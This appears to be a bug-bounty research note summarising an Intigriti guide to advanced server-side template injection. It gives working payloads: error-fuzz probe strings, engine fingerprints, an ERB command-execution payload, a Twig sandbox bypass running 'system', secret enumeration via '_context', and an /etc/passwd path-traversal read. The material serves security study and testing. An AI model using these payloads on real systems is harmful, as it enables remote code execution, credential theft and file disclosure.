# Intigriti: advanced SSTI (error-fuzz detect, sandbox bypass, custom-object weaponization)

- **Vuln type / sub-variant:** detection by error-fuzzing; per-engine fingerprint (Jinja2/Twig/ERB); Twig sandbox bypass; developer-object enumeration -> secret leak + file read.
- **Target type:** any input field; sandboxed Twig; apps exposing global template variables (secrets, file-access classes).
- **Recon signal:** send `{ } $ # @ %) " ' | {{ }} ${ <% <%= %>` to force a stack trace; identification is the hard part hunters overlook.
- **Root cause:** unsanitized input concatenated into the engine; sandboxes still expose reachable objects/filters.
- **Exploitation steps:**
  1. Error-fuzz to confirm injection point (stack trace).
  2. Fingerprint: Jinja2 `{{7*'7'}}`->7777777 vs Twig->49; ERB `<%= 7*7 %>`.
  3. ERB RCE: `%><%=`whoami`` -> root (break context with `%>`).
  4. Sandbox (Twig, direct funcs blocked): `{%block X%}whoamiINTIGRITIsystem{%endblock%}{%set y=block('X')|split('INTIGRITI')%}{{[y|first]|map(y|last)|join}}`.
  5. Custom objects: `{{_context|keys|join(',')}}` enumerates vars; `{{secrets.MYSQL_PASSWD}}` leaks env; `{{files.get_style_sheet('../../../../../etc/passwd')}}` path-traversal file read.
- **Bypasses used:** Twig `block`+`split`+`map` to run a filter-as-function; `_context` to enumerate undocumented developer objects.
- **Impact:** RCE (ERB), secret disclosure, arbitrary file read (sandboxed Twig).
- **Bounty:** not stated.
- **Lesson / pattern:** fundamentals = enumerate engine -> docs for global funcs (cmd/file/TCP) -> if sandboxed, leverage imported packages + developer objects. CSTI (Angular/Vue) is a different class (client-side).
- **Source:**
  - Title: SSTI: A complete guide to exploiting advanced SSTI
  - Author: blackbird-eu (Intigriti)
  - URL: https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-server-side-template-injection-ssti
  - Date: 2025-06-15
  - Disclosed report: none
  - Raw file: `sources/ssti/05-intigriti-advanced-ssti.md`
